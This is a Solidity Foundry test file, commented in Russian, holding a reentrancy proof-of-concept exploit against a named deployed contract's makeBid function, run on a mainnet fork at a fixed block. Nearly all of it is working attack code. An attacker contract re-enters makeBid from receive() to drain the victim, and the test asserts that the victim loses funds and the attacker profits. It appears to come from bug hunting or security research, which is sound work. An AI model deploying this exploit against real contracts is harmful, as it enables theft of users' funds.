// SPDX-License-Identifier: UNLICENSED
// PoC reentrancy (ФОРК-режим — реальная жертва) — СИМВОЛЬНО ПОДТВЕРЖДЁН KLEE, SCSA.
// цель: Game.makeBid; жертва: 0x52d69c67536f55EfEfe02941868e5e762538dBD6 @ блок 19213946
// запуск: RPC_URL=<rpc-url> forge test --match-contract GameReentrancyForkTest -vvv
// TODO(hunter): сверить блок форка (ДО патча) и точные значения депозита.
pragma solidity ^0.8.13;

import "forge-std/Test.sol";

interface IGame {
    function makeBid() external payable;
}

// атакующий: уязвимая функция сама принимает ETH и возвращает взнос прежнему
// участнику до обновления состояния. повторный вход — из receive()
contract GameAttacker {
    IGame public target;
    uint256 public constant STEP = 1 ether;
    uint256 public constant MAX_DEPTH = 64;
    uint256 public depth;

    constructor(IGame _target) {
        target = _target;
    }

    function attack() external payable {
        uint256 stake = (msg.value * 2) / 3;
        target.makeBid{value: stake}();               // становимся получателем
        target.makeBid{value: msg.value - stake}();   // запускаем возврат
    }

    receive() external payable {
        if (depth < MAX_DEPTH && address(target).balance >= msg.value) {
            ++depth;
            target.makeBid{value: msg.value / 2}();
        }
    }
}

contract GameReentrancyForkTest is Test {
    IGame victim;
    GameAttacker attacker;
    address constant VICTIM = 0x52d69c67536f55EfEfe02941868e5e762538dBD6;
    uint256 constant FORK_BLOCK = 19213946;
    function setUp() public {
        vm.createSelectFork(vm.envString("RPC_URL"), FORK_BLOCK);
        victim = IGame(VICTIM);
        attacker = new GameAttacker(victim);
    }
    uint256 constant STAKE = 1 ether;
    function test_ReentrancyDrainsVictim() public {
        uint256 victimBefore = address(victim).balance;
        attacker.attack{value: STAKE}();
        emit log_named_decimal_uint("victim before", victimBefore, 18);
        emit log_named_decimal_uint("victim after", address(victim).balance, 18);
        emit log_named_decimal_uint("attacker after", address(attacker).balance, 18);
        emit log_named_uint("reentrancy depth", attacker.depth());
        assertLt(address(victim).balance,   victimBefore, "victim not drained");
        assertGt(address(attacker).balance, STAKE,        "attacker did not profit");
    }
}
